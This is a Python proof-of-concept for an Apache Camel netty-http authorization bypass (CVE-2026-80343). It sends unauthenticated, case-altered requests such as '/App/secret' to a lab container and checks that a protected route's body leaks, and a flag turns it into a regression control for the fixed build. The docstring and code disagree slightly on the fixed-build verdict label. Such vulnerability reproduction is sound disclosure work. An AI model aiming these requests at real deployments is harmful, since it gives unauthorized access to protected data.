#!/usr/bin/env python3
"""CVE-2026-80343 -- Apache Camel camel-netty-http: security-constraint bypass
via case-altered context path (CWE-178).

THE BUG IN ONE SENTENCE
-----------------------
The netty-http consumer dispatches a request to an endpoint after a
case-INSENSITIVE context-path comparison (`DefaultContextPathMatcher` lowercases
both sides), but `HttpServerChannelHandler.extractTarget()` strips the context
path only when the raw `String.startsWith` succeeds -- case-SENSITIVE. When the
two disagree, the security constraint is evaluated against a target that still
contains the context path, so the configured inclusion (e.g. `/secret`) does not
match, the constraint is skipped, and the request is dispatched anyway.

Verified against the 4.22.0 sources jar, not inferred:

    // extractTarget, camel-netty-http 4.22.0
    if (path != null && target.startsWith(path)) {     // <- raw, case-sensitive
        path = path.toLowerCase(Locale.US);
        String match = target.toLowerCase(Locale.US);
        if (match.startsWith(path)) {
            target = target.substring(path.length());
        }
    }

    4.22.1 replaces the whole block with one case-insensitive comparison.

WHAT THIS SCRIPT ASSERTS
------------------------
  1. `/app/secret` with no credentials -> 401, and the body is NOT the
     protected payload.       (the constraint is genuinely active)
  2. `/App/secret` with no credentials -> 200 AND the body IS the protected
     payload.                 (constraint skipped, route reached)
  3. Two more case variants, so this is not a single lucky string.
  4. The 401 from step 1 carries a Basic challenge, so "constraint active" is
     confirmed by the server's own response header rather than by status alone.

Run it against both images. The verdict flips:

    affected  4.22.0 -> REPRO_VERDICT: PASS
    fixed     4.22.1 -> REPRO_VERDICT: FAIL  (which is the expected outcome:
                        the bypass is gone and /App/secret is 401 like /app/secret)

The `--expect` flag switches which outcome counts as a pass, so the same script
serves as both the exploit and the regression control without either result
being massaged into "PASS".

NOT CLAIMED
-----------
* This is an authorization bypass, not remote code execution. What is proven is
  that a request with no credentials reads a route the deployment marked as
  protected.
* Authentication is not attacked. The reproducer's authenticator rejects every
  credential by design, so no credential pair can be found anywhere -- the point
  is that the altered-case request never consults it.
* Real-world deployments that put their own auth in front of the Camel consumer
  (reverse proxy, Spring Security filter) are not bypassed by this. The bug is
  in the netty-http security constraint only.

Credit: CVE assigned by Apache; finder "Claude Security", fix by Andrea
Cosentino. Upstream reproducer: github.com/oscerd/CVE-2026-80343.
"""
import argparse
import sys
import time
import urllib.error
import urllib.request

CONTEXT = "/app"
PROTECTED = "/secret"
MARKER = "PROTECTED-ADMIN-DATA"


class NoProxy(urllib.request.ProxyHandler):
    """Host-mapped container ports must not go through the global HTTP proxy."""

    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def get(target, path, timeout=15):
    """Return (status, body, headers). Never raises -- a dead container is a
    finding, not a traceback."""
    req = urllib.request.Request(target.rstrip("/") + path, method="GET")
    try:
        with OPENER.open(req, timeout=timeout) as f:
            return f.status, f.read().decode("utf-8", "replace"), dict(f.headers)
    except urllib.error.HTTPError as e:
        raw = e.read() or b""
        return e.code, raw.decode("utf-8", "replace"), dict(e.headers or {})
    except Exception as e:                                    # noqa: BLE001
        return 0, "connection failed: %s" % e, {}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", default="http://127.0.0.1:8081",
                    help="netty-http consumer base URL (container port 8081)")
    ap.add_argument("--expect", choices=("vulnerable", "fixed"),
                    default="vulnerable",
                    help="which outcome counts as PASS: 'vulnerable' for the "
                         "4.22.0 image, 'fixed' for the 4.22.1 control")
    a = ap.parse_args()

    rows = []

    def row(kind, check, obs, ok):
        rows.append((kind, check, obs, ok))

    # ---- 1. the constraint is genuinely active on the configured case --------
    st, body, hdrs = get(a.target, CONTEXT + PROTECTED)
    challenged = "basic" in hdrs.get("WWW-Authenticate", "").lower()
    blocked = st == 401 and MARKER not in body
    row("control", "%s%s without credentials is rejected" % (CONTEXT, PROTECTED),
        "HTTP %s, challenge=%s, marker_in_body=%s"
        % (st, challenged, MARKER in body), blocked)
    row("control", "and the rejection is a Basic challenge, not a 404",
        "WWW-Authenticate=%r" % hdrs.get("WWW-Authenticate", ""), challenged)

    # ---- 2. the bypass ------------------------------------------------------
    time.sleep(0.3)
    st_b, body_b, _ = get(a.target, "/App" + PROTECTED)
    reached = st_b == 200 and MARKER in body_b
    row("exploit", "/App%s (context-path case altered) reaches the route"
        % PROTECTED,
        "HTTP %s, body=%r" % (st_b, body_b.strip()[:70]), reached)

    # ---- 3. more than one magic string --------------------------------------
    # The pause is not cosmetic. Fired back to back, three more requests land in
    # the same millisecond and the intra-second ordering on the wire becomes
    # ambiguous for anyone reading the pcap afterwards; a 300 ms gap keeps each
    # request/response pair legible in the capture.
    variants = ["/APP" + PROTECTED, "/aPp" + PROTECTED, "/App" + PROTECTED.upper()]
    bypassed = []
    for v in variants:
        time.sleep(0.3)
        s, b, _ = get(a.target, v)
        hit = s == 200 and MARKER in b
        bypassed.append((v, s, hit))
        row("exploit", "%s also bypasses" % v,
            "HTTP %s, marker=%s" % (s, MARKER in b), hit)

    # ---- 4. the served payload is the protected route's own body -------------
    # Not a status-code assertion: this is the exact constant the route sets.
    same_body = MARKER in body_b
    row("evidence", "the body is the protected route's own constant",
        "%r" % body_b.strip()[:70], same_body)

    # ---- report -------------------------------------------------------------
    # The last column reads "holds?" -- does the statement in `check` describe
    # what was observed. It is deliberately not called "result": on the fixed
    # build the exploit rows legitimately do NOT hold ("reaches the route" is
    # false because the request is 401), and a column labelled "result" would
    # read like the run itself failed. Which combination counts as PASS is
    # decided below, and it inverts for --expect fixed.
    print("%-9s %-58s %-46s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 132)
    for kind, check, obs, ok in rows:
        print("%-9s %-58s %-46s %s" % (kind, check, obs[:46], "YES" if ok else "no"))

    all_ok = all(r[3] for r in rows)
    print()
    if a.expect == "vulnerable":
        if all_ok:
            print("REPRO_VERDICT: PASS no-credential GET /App%s returned 200 with "
                  "%r; the same request in configured case returned 401."
                  % (PROTECTED, MARKER))
            print("               security constraint skipped, protected route reached.")
            return 0
        print("REPRO_VERDICT: FAIL expected a bypass on the 4.22.0 image but it did "
              "not reproduce; see the NO rows above.")
        return 1
    else:
        # On 4.22.1 every request must be 401, including the case-altered ones.
        leaked = [v for v, s, h in bypassed if h] + (
            ["/App" + PROTECTED] if reached else [])
        if not leaked and st_b == 401:
            print("REPRO_VERDICT: PAPER-FIX-CONFIRMED on the fixed build, /App%s "
                  "returns 401 like /app%s; no case variant leaked."
                  % (PROTECTED, PROTECTED))
            return 0
        print("REPRO_VERDICT: FAIL the fixed build still leaks: %s (see NO rows)."
              % (leaked or "baseline behaviour differs"))
        return 1


if __name__ == "__main__":
    sys.exit(main())
